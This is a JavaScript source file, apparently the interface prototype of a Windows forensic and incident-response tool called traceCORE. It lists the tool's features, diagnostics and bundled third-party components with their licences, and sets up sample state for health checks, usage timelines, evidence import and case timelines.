  { title: 'IT health check', items: ['Reads Windows event logs for the chosen period (7, 30, 90 days or set dates) and the computer\'s current settings.', 'Hardware & network is one choice in the window and produces two report areas.', 'Security software: every antivirus, anti-spyware and firewall product Windows Security Center lists (Defender, Malwarebytes and others, one or several), whether each is on and up to date, its program signature, and every time one was switched off, paused or changed in the period.', 'Advanced options add the Sysinternals programs you linked, Windows tools (battery report, quick network test, Windows Update and winget checks) and the Fix-it script.'] },
  { title: 'How the health check decides', items: ['Fixed rules in V7-Health-Report.ps1. Priorities: Act now (today), Fix soon (this week), Plan to fix (this month), Worth a look.', 'Score per area starts at 100: Act now −35, Fix soon −20, Plan to fix −8, Worth a look −3.'] },
  { title: 'Computer usage timeline', items: ['App-usage database (SRUM, a copy): minute-level program in front, keyboard and mouse input; kept about 30–60 days.', 'Security log 4624, 4647, 4800–4803: sign-in, sign-out, lock, unlock, screen saver. System log: start-ups, shut-downs and sleep.', 'Browser history copies: websites, and how each page was opened (typed, link, bookmark, ad).', 'The executive summary lists what is worth discussing: activity on work days, use outside work hours, non-work browsing by category, and the claimed-schedule check.'] },
  { title: 'Evidence timeline', items: ['For records that come from outside the computer. Anyone can use it with their own files; nothing is specific to one bank or carrier.', 'Files are copied into the case folder (originals untouched) and fingerprinted. For each file you choose what it is and which time zone its times are in.', 'Pictures and PDFs are read with OCR and every row is checked against its picture before it is used.'] },
  { title: 'Case timeline (7.2)', items: ['Every record keeps the time exactly as its source showed it, with that source\'s zone, and the moment in UTC. Reports convert from these when printed; the evidence copies are never changed.', 'Show times in: print any version in the case zone, another zone or UTC. Rows you edited whose times were converted are checked once per zone before a non-draft version. A source whose zone is not known is held out until it is set.', 'One case folder: add evidence and collection runs, let the tool compare them and draft the timeline, then review every row.', 'Each published version keeps its PDF, HTML, the rows as published and an evidence index with SHA-256 of every file. Row numbers stay fixed; new rows get letters.'] },
  { title: 'Incident trace', items: ['Remote-access tools, sign-ins, bank-session comparison, RSA token, malware, forensic toolkit, chain of custody.', 'Security software registered with Windows and its on/off history are saved as evidence and placed on the case timeline.', 'Mailboxes are read where they are; only matching messages are exported. The RSA token is hashed only and quarantined malware is listed only.', 'Result: one master PDF, appendices, a Case-Timeline CSV, the evidence packed into ZIPs as the run goes (each file checked inside its ZIP before the loose copy is removed) and a chain-of-custody record.', 'Packed runs open in the case timeline directly; nothing needs unzipping by hand.'] },
  { title: 'Deleted files', items: ['Every file deleted during the case period, with the exact time from the NTFS change journal or the Recycle Bin. traceCORE reads NTFS itself (its own code, read-only; no third-party licence).', 'Files that give context are recovered as evidence: browser and app history and caches, user files and downloads, temp files and traces, programs and scripts. Order: the Recycle Bin copy, a shadow copy, then clusters NTFS still marks as free. Nothing is carved.', 'Routine updates (Windows Update, Defender and other definitions, Office, browsers) are summarized as update bursts, so the timeline shows when the system updated without thousands of rows.'] },
  { title: 'Offline examination and the bootable USB', items: ['The drive can start a computer by itself. The boot partition holds Microsoft Windows PE (Microsoft-signed, so it starts with Secure Boot on); the IT-TOOLKIT partition holds this tool and the Reports folder.', 'A BitLocker drive is unlocked with its recovery key or password. Keys are never saved or logged.', 'Security software on the disk is found from installed programs, services and folders; its on/off history comes from the copied logs.'] },
  { title: 'Fix-it script (Advanced option)', items: ['The checks never change anything. When "Write a Fix-it script" is ticked, the health check also saves a PowerShell script made for that computer and that run.', 'Running the script shows each item, why, and how to undo it. Nothing changes unless it is run with -Apply; it asks before each item and makes a restore point first.'] },
  { title: 'Never read or changed', items: ['Passwords and BitLocker recovery keys are never saved or logged. Defender exclusions are never added automatically.', 'The run log (Reports\\_logs) records only what the tool did: steps, timings, program exit codes, errors with the script line, and the starting conditions.'] },
  { title: 'Setting up the dedicated flash drive', items: ['Option A – bootable tool USB (recommended): Build-WinPE-USB.ps1 makes a Secure Boot Windows PE partition and an IT-TOOLKIT partition. It needs the Windows ADK on your PC.', 'Option B – tool only (no boot): copy the package to any drive and open traceCORE.exe or START-HERE.cmd.'] }
];

// ---------- Diagnostics (V72-Diag.ps1) ----------
var DIAG = [
  { cat: 'ACCESS DENIED', key: 'access', kind: 'red', title: 'autorunsc64.exe exited 5 after 3.2 s', help: 'No permission. Run as administrator, or the item is protected by Windows.', where: 'V7-Health.ps1:43 · HealthWorker · 1 time · 1 run' },
  { cat: 'BLOCKED', key: 'blocked', kind: 'red', title: 'Antivirus removed tools\\yara\\yara64.exe', help: 'Check Windows Security › Protection history. No exclusion is added without your approval.', where: 'V5-Forensic.ps1:366 · CaseReviewWorker · 2 times · 2 runs' },
  { cat: 'NOT FOUND', key: 'notfound', kind: 'gray', title: 'No events were found in Microsoft-Windows-WinRM/Operational', help: 'Something the step looks for is not on this computer (often normal).', where: 'V7-Health.ps1:211 · HealthWorker · 6 times · 4 runs' },
  { cat: 'MISSING TOOL', key: 'missing', kind: 'orange', title: 'Sysinternals tools are not linked', help: 'Get them in Settings › Components. The checks that use them were skipped and the report says so.', where: 'Preflight.ps1 · HealthWorker · 3 runs', publicOnly: true }
];

// ---------- Settings (addons\components.json) ----------
var COMPONENTS = [
  { id: 'sysinternals', terms: 'https://learn.microsoft.com/sysinternals/license-terms', termsName: 'Sysinternals licence terms', check: 'Signed · Microsoft Corporation', checkNote: 'Only programs with a valid Microsoft signature are accepted.', host: 'live.sysinternals.com', group: 'get', name: 'Sysinternals tools', maker: 'Microsoft (Sysinternals)', licence: 'Sysinternals Software License Terms (free; redistribution not permitted)', why: "Microsoft does not offer distribution licences for Sysinternals tools, even when given away free, so traceCORE can't ship them. Get them from Microsoft once and link them to this drive.", purpose: 'Start-up items (Autoruns), file signatures (Sigcheck), network connections (Tcpvcon), signed-in users (PsLoggedon), system summary (PsInfo), processor features (Coreinfo), service permissions (AccessChk), folder sizes (Du). Until linked, those checks are skipped and the report says so.', usedBy: 'IT health check (advanced options) · Incident trace (deep collection)', page: 'https://learn.microsoft.com/sysinternals/' },
  { id: 'velociraptor', group: 'get', name: 'Velociraptor 0.77.3 (optional fallback)', maker: 'Rapid7 / Velocidex', licence: 'AGPL-3.0 (copyleft; not shipped with traceCORE)', why: "Velociraptor's licence (AGPL) requires shipping its source code with every copy, so traceCORE does not include it. traceCORE's own NTFS reader now does the raw copies and the change journal; Velociraptor is only used if that reader cannot run on a computer (for example under an application control policy).", purpose: 'Raw NTFS copies of locked files and the USN change journal, when traceCORE\'s own reader cannot run.', usedBy: "Incident trace > Raw NTFS copy and USN journal (fallback only)", page: 'https://github.com/Velocidex/velociraptor/releases/tag/v0.77.3', terms: 'https://github.com/Velocidex/velociraptor/blob/master/LICENSE', termsName: 'AGPL-3.0 licence', files: ['velociraptor.exe'], check: 'Signed · Rapid7 LLC', checkNote: 'Only a copy with a valid Rapid7 LLC signature is accepted.', host: 'github.com (the maker\'s release)', parts: [{"part": "velociraptor.exe", "step": "Incident trace > Raw NTFS copy and USN journal", "reads": "The drive directly, only when traceCORE's own NTFS reader cannot run (for example under application control)", "gives": "The same copies the NTFS reader makes: master file table, SOFTWARE hive, SRUM database, page file, and the change journal"}] },
  { id: 'libpff', group: 'get', name: 'libpff 20261030 (pypff for Python 3.13)', maker: 'Joachim Metz', licence: 'LGPL-3.0-or-later (copyleft; not shipped with traceCORE)', why: "libpff's licence (LGPL) carries obligations when it is shipped, so traceCORE does not include it. Get the maker's Python package from PyPI once and link it; traceCORE checks its fingerprint before every use.", purpose: 'Reads classic Outlook PST/OST files in place. Without it, new Outlook and Teams are still read; classic Outlook files are listed as not read.', usedBy: "Incident trace > Outlook and Teams (offline)", page: 'https://pypi.org/project/libpff-python/20261030/', terms: 'https://github.com/libyal/libpff/blob/main/COPYING.LESSER', termsName: 'LGPL-3.0 licence', files: ['pypff.cp313-win_amd64.pyd'], check: 'Fingerprint matches the maker\'s release', checkNote: 'The maker does not sign this file, so only a copy whose SHA-256 matches the published release is accepted.', host: 'files.pythonhosted.org (PyPI)', parts: [{"part": "pypff (libpff for Python)", "step": "Incident trace > Outlook and Teams (offline)", "reads": "Classic Outlook .pst and .ost files, read in place without signing in", "gives": "Messages that match the incident rules (senders, subjects, words, addresses), exported with their times; nothing else is copied"}] },
  { id: 'bulk_extractor', group: 'get', name: 'bulk_extractor 2.2.0 (optional)', maker: 'Simson Garfinkel', licence: 'GPL-3.0-or-later (copyleft; not shipped with traceCORE)', why: "bulk_extractor's licence (GPL) requires shipping its source code with every copy, so traceCORE does not include it. Link it here to search the page file for web and email addresses left in memory.", purpose: 'Searches a copy of the Windows page file for web addresses, domains and email addresses.', usedBy: "Incident trace > Pagefile memory-remnant search", page: 'https://github.com/simsong/bulk_extractor/releases/tag/v2.2.0', terms: 'https://github.com/simsong/bulk_extractor/blob/main/LICENSE.md', termsName: 'GPL-3.0 licence', files: ['bulk_extractor64.exe'], check: 'Fingerprint matches the maker\'s release', checkNote: 'Only a copy whose SHA-256 matches the published 2.2.0 release is accepted.', host: 'github.com (the maker\'s release)', parts: [{"part": "bulk_extractor64.exe", "step": "Incident trace > Pagefile memory-remnant search", "reads": "A copy of pagefile.sys (memory Windows wrote to disk)", "gives": "Web addresses, domains and email addresses that were in memory, even if history was cleared; the ones that match the case are listed in the report"}] },
  { id: 'tcntfs', group: 'inc', name: 'traceCORE NTFS reader', maker: 'Elemental Enterprise', licence: 'Part of traceCORE', why: 'traceCORE\'s own code: reads NTFS directly, read-only.', purpose: 'Copies locked files ($MFT, registry hives, SRUDB.dat, page file), lists and recovers deleted files, reads the USN change journal.', usedBy: "Incident trace > Raw NTFS copy and USN journal · Incident trace > Deleted files (case period) · Offline examination > Find deleted files", page: '', parts: [{"part": "Raw copy", "step": "Incident trace > Raw NTFS copy and USN journal", "reads": "The NTFS file system directly, bypassing Windows file locks", "gives": "Copies of locked files: the master file table, SOFTWARE hive, SRUM database and (optionally) the page file"}, {"part": "Change journal", "step": "Incident trace > Raw NTFS copy and USN journal", "reads": "The USN change journal", "gives": "When each file was created, changed, renamed or deleted in the period (usn-journal-case-window.jsonl, plus usn-key-file-changes.csv for files such as the browser history)"}, {"part": "Deleted files", "step": "Incident trace > Deleted files (case period); Offline examination", "reads": "File records marked deleted, the Recycle Bin and shadow copies", "gives": "Every file deleted in the period with its path and times; files that matter recovered and hashed; Windows and security updates grouped as update bursts"}] },
  { id: 'sqlite', group: 'inc', name: 'SQLite command-line shell 3.54.1', maker: 'SQLite (D. Richard Hipp)', licence: 'Public domain', why: 'Shipped on the drive.', purpose: 'Reads copies of browser history databases.', usedBy: "Usage timeline > Websites · Incident trace > RSA authenticator review", page: 'https://sqlite.org/', parts: [{"part": "sqlite3.exe", "step": "Usage timeline; Incident trace > RSA authenticator review", "reads": "Copies of the Edge, Chrome and Firefox history databases (never the originals)", "gives": "Pages visited and downloads, with times, for the timeline and the bank-session comparison"}] },
  { id: 'managedesent', group: 'inc', name: 'ManagedEsent 1.9.4', maker: 'Microsoft', licence: 'MIT', why: 'Shipped on the drive under its own licence.', purpose: 'Reads copies of the SRUM app-usage database.', usedBy: "Usage timeline > App use · Incident trace > RSA authenticator review · Case timeline", page: 'https://github.com/microsoft/ManagedEsent', parts: [{"part": "Esent.Interop.dll", "step": "Usage timeline; Incident trace > RSA authenticator review", "reads": "A copy of SRUDB.dat, Windows' record of app and network use (usually the last 30 to 60 days)", "gives": "Which apps ran, for how long, with keyboard, microphone and network activity per hour"}] },
  { id: 'tesseract', group: 'inc', name: 'Tesseract OCR 5, Leptonica 1.82, English model', maker: 'Tesseract OCR project; Charles Weld; Dan Bloomberg', licence: 'Apache-2.0 (Tesseract, wrapper, model); BSD-2-Clause (Leptonica)', why: 'Shipped on the drive under its own licence.', purpose: 'Reads text from screenshots and scanned PDFs.', usedBy: "Evidence timeline > Add screenshots or scanned PDFs", page: 'https://github.com/tesseract-ocr/tesseract', parts: [{"part": "Tesseract OCR", "step": "Evidence timeline > import", "reads": "Screenshots and scanned PDFs you add (bank portals, phone call logs, texts)", "gives": "The text in the picture, turned into rows you check before they are used"}] },
  { id: 'vcredist', group: 'inc', name: 'Microsoft Visual C++ runtime 14.51 (app-local)', maker: 'Microsoft', licence: 'Microsoft Visual Studio redistributable files', why: 'Shipped on the drive as a redistributable.', purpose: 'Runtime the Tesseract libraries need.', usedBy: "Evidence timeline (needed by Tesseract)", page: 'https://learn.microsoft.com/cpp/windows/latest-supported-vc-redist', parts: [{"part": "Visual C++ runtime", "step": "Evidence timeline", "reads": "Nothing; it is a support library", "gives": "Lets the Tesseract libraries run from the tool folder without installing anything"}] },
  { id: 'yara', group: 'inc', name: 'YARA 4.6.0', maker: 'VirusTotal', licence: 'BSD-3-Clause', why: 'Shipped on the drive under its own licence.', purpose: 'Signature scan of selected files.', usedBy: "Incident trace > Optional current scans", page: 'https://virustotal.github.io/yara/', parts: [{"part": "yara64.exe", "step": "Incident trace > Optional current scans", "reads": "Files in the folder you choose to scan (within size limits); nothing is changed or removed", "gives": "Files matching known malware patterns, with the rule name that matched"}] },
  { id: 'signature-base', group: 'inc', name: 'signature-base YARA rules (about 1,800 rules)', maker: 'Florian Roth / Nextron Systems', licence: 'Detection Rule License 1.1 (the rule author is shown with every match)', why: 'Shipped on the drive. The rule author is shown with every match, as the licence asks.', purpose: 'Rules for crimeware, remote-access trojans, stealers and hacking tools.', usedBy: "Incident trace > Optional current scans (rules for YARA)", page: 'https://github.com/Neo23x0/signature-base', parts: [{"part": "Curated rules (about 1,800)", "step": "Incident trace > Optional current scans", "reads": "Used by YARA", "gives": "Matches for crimeware, remote-access trojans, password stealers and hacking tools"}] },
  { id: 'eztools', group: 'inc', name: 'Eric Zimmerman tools 2026.10 (MFTECmd, SrumECmd, SQLECmd)', maker: 'Eric Zimmerman', licence: 'MIT', why: 'Shipped on the drive under its own licence.', purpose: 'Parses the MFT, USN journal, SRUM and SQLite databases.', usedBy: "Incident trace > File-system timeline · Incident trace > SRUM cross-check · Incident trace > Browser database parse", page: 'https://ericzimmerman.github.io/', parts: [{"part": "MFTECmd", "step": "Incident trace > File-system timeline (MFTECmd)", "reads": "The master file table copy", "gives": "Every file's created, changed and accessed times in one timeline"}, {"part": "SrumECmd", "step": "Incident trace > SRUM cross-check (SrumECmd)", "reads": "The SRUM database copy", "gives": "A second, independent read of app and network use, to confirm the first one"}, {"part": "SQLECmd", "step": "Incident trace > Browser database parse (SQLECmd)", "reads": "Copies of browser databases", "gives": "A standard parse of history and downloads, to cross-check the other browser readers"}] },
  { id: 'hindsight', group: 'inc', name: 'Hindsight 2026.06', maker: 'Ryan Benson (Obsidian Forensics)', licence: 'Apache-2.0 (source included)', why: 'Shipped on the drive under its own licence.', purpose: 'Browser history and cache timeline.', usedBy: "Incident trace > Browser history deep parse", page: 'https://github.com/obsidianforensics/hindsight', parts: [{"part": "hindsight.exe", "step": "Incident trace > Browser history deep parse (Hindsight)", "reads": "Copies of Chrome and Edge profiles (password and cookie stores are left out)", "gives": "Full history, downloads and browser settings, in one timeline"}] },
  { id: 'sqlite-dissect', group: 'inc', name: 'DC3 SQLite Dissect 1.0.0', maker: 'Department of Defense Cyber Crime Center (DC3)', licence: 'DC3 SQLite Dissect Open Source License (source included)', why: 'Shipped on the drive under its own licence.', purpose: 'Recovers deleted records from SQLite databases.', usedBy: "Incident trace > Deleted browser record carving", page: 'https://github.com/dod-cyber-crime-center/sqlite-dissect', parts: [{"part": "sqlite_dissect.exe", "step": "Incident trace > Deleted browser record carving (SQLite Dissect)", "reads": "The free space inside browser history databases", "gives": "History records that were deleted or cleared but are still in the file"}] },
  { id: 'ccl', group: 'inc', name: 'CCL Chromium Reader 0.3.19', maker: 'CCL Forensics', licence: 'MIT (source included)', why: 'Shipped on the drive under its own licence.', purpose: 'Browser cache, Teams and new Outlook data.', usedBy: "Incident trace > Browser cache decode · Incident trace > Outlook and Teams (offline)", page: 'https://github.com/cclgroupltd/ccl_chromium_reader', parts: [{"part": "CCL Chromium Reader", "step": "Incident trace > Browser cache decode (CCL)", "reads": "The Edge and Chrome cache", "gives": "Pages and files that were loaded, even if history was cleared"}, {"part": "CCL Chromium Reader", "step": "Incident trace > Outlook and Teams (offline)", "reads": "New Outlook and Teams local storage", "gives": "Chats and messages that match the incident rules"}] },
  { id: 'python', group: 'inc', name: 'Python 3.13.17 (private copy)', maker: 'Python Software Foundation', licence: 'PSF-2.0', why: 'Shipped on the drive; nothing is installed.', purpose: 'Runs Hindsight, SQLite Dissect and CCL without installing anything.', usedBy: "Incident trace (runs Hindsight, SQLite Dissect, CCL and libpff)", page: 'https://www.python.org/', parts: [{"part": "Python 3.13 (private copy)", "step": "Incident trace", "reads": "Nothing itself", "gives": "Runs the browser and email readers from the tool folder; nothing is installed on the computer"}] },
  { id: 'dotnet10', group: 'inc', name: '.NET 10.0.14 runtime (private copy)', maker: 'Microsoft', licence: 'MIT (with third-party notices)', why: 'Shipped on the drive; nothing is installed.', purpose: 'Runs the Eric Zimmerman tools without installing anything.', usedBy: "Incident trace (runs MFTECmd, SrumECmd, SQLECmd)", page: 'https://dotnet.microsoft.com/', parts: [{"part": ".NET 10 (private copy)", "step": "Incident trace", "reads": "Nothing itself", "gives": "Runs the Eric Zimmerman tools from the tool folder; nothing is installed on the computer"}] },
  { id: 'font-metrics', group: 'inc', name: 'Standard PDF font metrics', maker: 'Adobe (Core 14 AFM metrics)', licence: 'See LICENSE-FONT-METRICS.txt', why: 'Shipped on the drive.', purpose: 'Text widths for the built-in PDF writer.', usedBy: "Every PDF report", page: '' },
  { id: 'powershell', group: 'win', name: 'Windows PowerShell 5.1 and .NET Framework 4.7.2+', maker: 'Microsoft', licence: 'Part of Windows', why: 'Part of Windows. Nothing to get.', purpose: 'Runs the tool.', usedBy: "Everything", page: 'https://learn.microsoft.com/powershell/' },
  { id: 'edge', group: 'win', name: 'Microsoft Edge', maker: 'Microsoft', licence: 'Part of Windows', why: 'Part of Windows. Nothing to get.', purpose: 'Prints timeline PDFs in the final style. Without it, a plainer PDF is made.', usedBy: "Case timeline (PDF printing)", page: 'https://www.microsoft.com/edge' },
  { id: 'winget', group: 'win', name: 'Windows Package Manager (winget)', maker: 'Microsoft', licence: 'Part of Windows (App Installer)', why: 'Part of Windows. Nothing to get.', purpose: 'Checks for and installs updates from each software maker.', usedBy: "IT health check (optional update check) · Fix-it script", page: 'https://learn.microsoft.com/windows/package-manager/' },
  { id: 'adk', group: 'build', name: 'Windows ADK and Windows PE add-on', maker: 'Microsoft', licence: 'Free download from Microsoft; Windows PE is built on your PC, never shipped', why: 'Only needed on your own PC to build a bootable USB.', purpose: 'Builds the Secure Boot Windows PE start-up partition.', usedBy: "Make a bootable USB (Build-WinPE-USB.ps1)", page: 'https://learn.microsoft.com/windows-hardware/get-started/adk-install' },
  { id: 'artifact-signing', group: 'build', name: 'Azure Artifact Signing client tools', maker: 'Microsoft', licence: 'Free tools; the signing service is a paid Azure subscription in your organization\'s name', why: 'Only needed on your own PC to build a signed release.', purpose: 'Signs traceCORE.exe and the scripts with your verified identity.', usedBy: "Signed releases (build\\Build-Release.ps1)", page: 'https://learn.microsoft.com/azure/artifact-signing/' }
];
var SYS_FILES = ['autorunsc64.exe', 'sigcheck64.exe', 'tcpvcon64.exe', 'PsLoggedon64.exe', 'PsInfo64.exe', 'Coreinfo64.exe', 'accesschk64.exe', 'du64.exe'];

var OTHER_NOTE = 'In the real tool this opens ';

class Component extends DCLogic {
  constructor(props) {
    super(props);
    var rowState = {};
    ROWS.forEach(function (r) { rowState[r.id] = { status: r.status, edit: r.edit || '', decision: 'keep' }; });
    var evRows = {};
    EV_ROWS.forEach(function (r) { evRows[r.id] = { time: r.time, what: r.what, include: true, checked: !r.low }; });
    var fChecks = {};
    F_CHECKS.forEach(function (c) { fChecks[c.id] = c.on; });
    this.state = {
      screen: 'home', toast: '',
      // general settings (settings.json)
      org: 'Elemental Enterprise', examiner: 'examiner', tz: 'Eastern', healthDaysSetting: '30', logDays: '14', openWhenDone: true, allowDl: true,
      // health
      health: 'start', progress: 0, healthDays: '30', hcFrom: '2026-10-24', hcTo: '2026-11-23', ranNow: false,
      hcAreas: { Performance: true, Security: true, Updates: true, Hardware: true },
      opt: { Autoruns: true, AccessChk: true, SystemSummary: true, Du: true, BatteryReport: true, QuickNetworkTest: true, OnlineUpdateSearch: false, WingetCheck: false, FixScript: false },
      advOpen: false, hcTicket: '', hcTech: '', hcReason: '', findOpen: '', findTab: 'priority', fix: { a: true, b: true, c: true, d: true }, lastHadFix: true,
      // usage
      uStage: 'form', uUser: 'user2', uFrom: '2026-11-01', uTo: '2026-11-12', uStart: '8:00 AM', uEnd: '4:30 PM',
      uSites: 'example.com; accounting.example; examplebank.com; payroll.example', uSchedule: '', uFullUrls: false, uShadow: true, uCase: '', uMsg: '', uMsgKind: '', uProgress: 0, uTab: 'summary', uDay: 2,
      // evidence
      evTab: 'add', evFiles: [
        { name: 'Example Bank sign-ins 11-02.png', size: 'PNG · 388 KB', kind: EV_KINDS[0], tz: 'Eastern', who: '' },
        { name: 'ATT-call-detail-Nov.pdf', size: 'PDF · 2 pages · 96 KB', kind: EV_KINDS[1], tz: 'UTC', who: '' },
        { name: 'user1-statement.csv', size: 'CSV · 3 KB', kind: EV_KINDS[3], tz: 'Eastern', who: 'user1' }
      ], evExtra: 0, evRead: false, evRows: evRows, evSel: 'e2', evOnlyCheck: false, evMsg: '', evMsgKind: '', evUseInCase: true, evBuilt: false, evBuildMsg: '',
      evKnown: [
        { value: '412-555-0142', type: 'Phone', label: 'fake Example Bank caller', trust: 'Theirs', note: 'Caller ID shown as Example Bank' },
        { value: '203.0.113.248', type: 'IP', label: 'attacker', trust: 'Theirs', note: '' },
        { value: '203.0.113.30', type: 'IP', label: 'office', trust: 'Ours', note: 'Office internet' }
      ],
      // case timeline
      pubZone: 'Eastern', zoneChecked: {}, zoneCheckOpen: false, zoneCheckFinal: false, srcZones: { B01: 'Case', B02: 'Case', B03: 'Case', C01: 'Case', S01: 'Case' },
      caseTab: 'review', filter: 'all', selected: 'T14', rows: rowState, editText: rowState.T14.edit,
      labels: copy(DEFAULT_LABELS),
      versions: [
        { v: 'v6', tag: 'FINAL', text: '131 rows · printed by Edge', when: 'Nov 23, 8:43 PM', zone: 'Eastern' },
        { v: 'v5', tag: '', text: '130 rows · plain PDF (no browser)', when: 'Nov 23, 8:40 PM', zone: 'Eastern' },
        { v: 'v2', tag: 'DRAFT', text: '129 rows · 5 not yet reviewed', when: 'Nov 23, 8:39 PM', zone: 'Eastern' }
      ],
      // incident trace
      fStep: 0, fMax: 0, fCase: 'CASE-2026-0001', fNotes: '', fUsers: { user1: true, user2: true, Administrator: true },
      fBank: 'E:\\case\\bank-sessions.csv', fStm: 'E:\\case\\statements.csv',
      fFrom: '2026-11-02', fFromT: '00:00', fTo: '2026-11-05', fToT: '23:59', fWhole: true, fTimes: '2026-11-02 10:20-11:45', fTerms: F_TERMS, fMailCopy: true,
      fChecks: fChecks, fScanFolder: 'C:\\Users\\user1\\Downloads', fLimit: '20', fKeepPage: false,
      fSaveTo: 'E:\\Reports\\IncidentTrace_WORKSTATION-01', fPre: '', fOpenPdf: true, fMsg: '', fMsgKind: '', fPct: 0, fOpenStage: '',
      // offline
      oFrom: 'win', oStage: 'setup', oSel: 'D', oUnlocked: {}, oUnlockOpen: false, oByKey: true, oSecret: '', oShow: false, oUnlockErr: '',
      oEvid: true, oBrowser: true, oWu: false, oDel: true, oHealth: true, oDays: '30', oCase: '', oMsg: '', oMsgKind: '', oProgress: 0,
      // other screens
      guideOpen: 'Five ways to use one drive', repFilter: 'all', diagFilter: 'all',
      cmSel: 'm:dbach', cmNew: '', cmErr: '', cmCustody: false, itVals: {}, cmItEditing: false, cmItPick: [], itSel: 'ee', itStep: 2, itRole: 'msp', itPick: {}, itFoundOff: {}, itNameIn: 'Elemental Enterprise – MSP', itUseFor: 'Every new client (default)', raSel: 'sc2', raRec: '', peCat: 'review', peFilter: 'all', peSel: 'p1', peRec: '', cvSel: 'src:Security', exRes: null, exDlg: null, exBusy: false, exErr: '', alOs: '', alQ: '', alFq: '', alFc: '', alFs: '', alFv: '', alFd: '', alN: 50, alSel: '', cxSel: 'e1', imSel: 'f1', m3Step: 'in', m3Sel: 'signins', m3Off: { methods: false }, m3From: '2026-10-19', m3To: '2026-11-28', imOff: { f6: true }, imWho: 'R. Alvarez, Keystone Incident Response', imOn: 'Copy of WORKSTATION-01 event logs and KAPE triage, 25 Nov 2026', cxDone: { t1: '25 Nov 2:02 PM · tech1' }, tlKinds: [], tlAccts: [], tlSrcs: [], tlText: '', tlRange: 'window', tlSel: 't7', tlPins: { t4: true, t7: true }, tlNotes: { t7: 'Signed in at the keyboard while the clock was moved ahead; real time about 10:20 AM.' }, tlPage: 1, fdSel: 'f1', fdFilter: 'all', fdRec: '', fdStatusX: {}, eQuick: false, cmOpen: 'c1', cmIn: { c1: true, c2: true, c3: false, c4: false }, cmUses: {}, ghState: 'off', uInst: {}, uSel: 'app', uPct: 0, uBusy: '', uPrev: {}, defVer: '2026.11.25', defAge: '2 days old', defAgeDays: 2, defLearned: 37, defMsg: '', defUpd: -1, eFrom: 'file', eStage: 'pick', eTab: 'checks', eRowSel: '', eChecked: {}, olSel: 'when', kpExists: false, kpUnlocked: false, kpPass: '', kpPass2: '', kpErr: '', eSel: 'phish', ePasted2: false, ePct: 0, eNet: true, eUpdated: {}, eUpdating: false, eUpdPct: 0, eWhy: {}, ePasted: E_PASTE_SAMPLE, ePasteErr: '',
      fTopics: { bank: true }, fBanks: 'Example Bank', fApprovers: 'Approver A, Approver B', fPayees: 'Vendor A, Vendor B', fPayChange: '',
      olOffer: true, olAsk: true, olUsSubmit: false, olKeys: { vt: '', us: '', mx: '' }, olDraft: { vt: '', us: '', mx: '' }, olErr: {},
      setTab: 'components', comp: 'sysinternals', accepted: false, linked: { sysinternals: false, velociraptor: false, libpff: false, bulk_extractor: false }, dl: -1, dlFor: ''
    };
  }

  componentWillUnmount() { var t = this.timers || {}; for (var k in t) { if (t[k]) { clearInterval(t[k]); } } }

  tick(name, ms, fn) {
    var self = this;
    this.timers = this.timers || {};
    if (this.timers[name]) { clearInterval(this.timers[name]); }
    this.timers[name] = setInterval(function () { if (fn() === false) { clearInterval(self.timers[name]); self.timers[name] = null; } }, ms);
  }
  stop(name) { if (this.timers && this.timers[name]) { clearInterval(this.timers[name]); this.timers[name] = null; } }

  go(screen, extra) { var s = { screen: screen, toast: '' }; if (extra) { for (var k in extra) { s[k] = extra[k]; } } this.setState(s); }
  say(text) { this.setState({ toast: text }); }
  sysReady() { return (this.props.edition ?? 'Internal') === 'Internal' || this.state.linked.sysinternals; }

  // ----- health
  startHealth() {
    var self = this;
    this.setState({ health: 'running', progress: 0, toast: '' });
    this.tick('health', 180, function () {
      var p = Math.min(100, self.state.progress + 2);
      if (p >= 100) { self.setState({ progress: 100, health: 'results', ranNow: true, lastHadFix: self.state.opt.FixScript, toast: self.state.openWhenDone ? 'Check finished. The report was saved to Reports\\Health on this drive.' : '' }); return false; }
      self.setState({ progress: p }); return true;
    });
  }

  // ----- usage
  buildUsage() {
    var s = this.state;
    var hrs = /^(1[0-2]|0?[1-9]):[0-5][0-9] ?(AM|PM)$/i;
    if (!s.uUser) { this.setState({ uMsg: 'Choose a Windows user.', uMsgKind: 'err' }); return; }
    if (!(s.uTo > s.uFrom)) { this.setState({ uMsg: 'The end of the period must be after the start.', uMsgKind: 'err' }); return; }
    if (!hrs.test(s.uStart.trim()) || !hrs.test(s.uEnd.trim())) { this.setState({ uMsg: 'Work hours must look like 8:00 AM and 4:30 PM.', uMsgKind: 'err' }); return; }
    var self = this;
    this.setState({ uStage: 'running', uProgress: 0, uMsg: '', toast: '' });
    this.tick('usage', 150, function () {
      var p = Math.min(100, self.state.uProgress + 2);
      if (p >= 100) { self.setState({ uProgress: 100, uStage: 'results', uTab: 'summary' }); return false; }
      self.setState({ uProgress: p }); return true;
    });
  }

  // ----- evidence
  setEvFile(i, key, value) {
    var files = this.state.evFiles.slice(); var f = copy(files[i]); f[key] = value; files[i] = f; this.setState({ evFiles: files });
  }
  setEvRow(id, key, value) {
    var rows = copy(this.state.evRows); var r = copy(rows[id]); r[key] = value; if (key === 'time' || key === 'what') { r.checked = true; } rows[id] = r; this.setState({ evRows: rows, evSel: id });
  }
  setKnown(i, key, value) {
    var k = this.state.evKnown.slice(); var r = copy(k[i]); r[key] = value; k[i] = r; this.setState({ evKnown: k });
  }

  // ----- case timeline
  needsReview(id) { var st = this.state.rows[id].status; return st === 'new' || st === 'changed'; }
  selectRow(id) { this.setState({ selected: id, editText: this.state.rows[id].edit }); }
  updateRow(id, patch, extra) {
    var rows = copy(this.state.rows); var r = copy(rows[id]);
    for (var p in patch) { r[p] = patch[p]; }
    rows[id] = r;
    var s = { rows: rows }; if (extra) { for (var e in extra) { s[e] = extra[e]; } }
    this.setState(s);
  }
  heldSources() { var z = this.state.srcZones; return Object.keys(z).filter(function (k) { return z[k] === 'Not known yet'; }); }
  zonePending() {
    var s = this.state; if (s.pubZone === 'Eastern') { return []; }
    return ROWS.filter(function (r) { var rs = s.rows[r.id]; return rs.decision !== 'out' && rs.edit && /\d:\d\d/.test(rs.edit) && !s.zoneChecked[r.id + '|' + s.pubZone + '|' + rs.edit]; });
  }
  tryPublish(final) {
    if (this.heldSources().length && final !== 'draft') { this.say('Set the time zone for ' + this.heldSources().join(', ') + ' first: its records are held out of the timeline. Or publish as a draft.'); return; }
    if (final !== 'draft' && this.zonePending().length) { this.setState({ zoneCheckOpen: true, zoneCheckFinal: final }); return; }
    this.publish(final === true);
  }
  publish(final) {
    var self = this;
    var pending = ROWS.filter(function (r) { return self.needsReview(r.id); }).length;
    var kept = 129 - ROWS.filter(function (r) { return self.state.rows[r.id].decision === 'out'; }).length;
